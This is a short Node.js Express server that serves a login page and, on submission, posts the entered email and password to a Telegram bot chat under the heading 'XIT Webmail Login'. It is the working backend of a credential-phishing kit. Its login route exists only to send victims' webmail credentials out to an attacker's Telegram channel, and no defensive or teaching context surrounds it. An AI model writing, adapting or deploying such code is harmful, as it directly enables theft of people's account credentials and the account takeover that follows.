require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();

// This allows the server to read JSON data from the form
app.use(express.json());

// This tells the server: "When someone visits the homepage, show login.html"
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'login.html'));
});

// This handles the login button click
app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;

  if (!email || !password) {
    return res.status(400).json({ ok: false, error: 'Missing fields' });
  }

  const text = `🔐 XIT Webmail Login\n\n📧 Email: ${email}\n🔑 Password: ${password}`;

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: process.env.CHAT_ID,
        text: text
      })
    });

    const tgData = await tgRes.json();

    if (tgData.ok) {
      return res.json({ ok: true });
    } else {
      console.error('Telegram error:', tgData);
      return res.status(502).json({ ok: false, error: tgData.description });
    }
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on http://localhost:${PORT}`));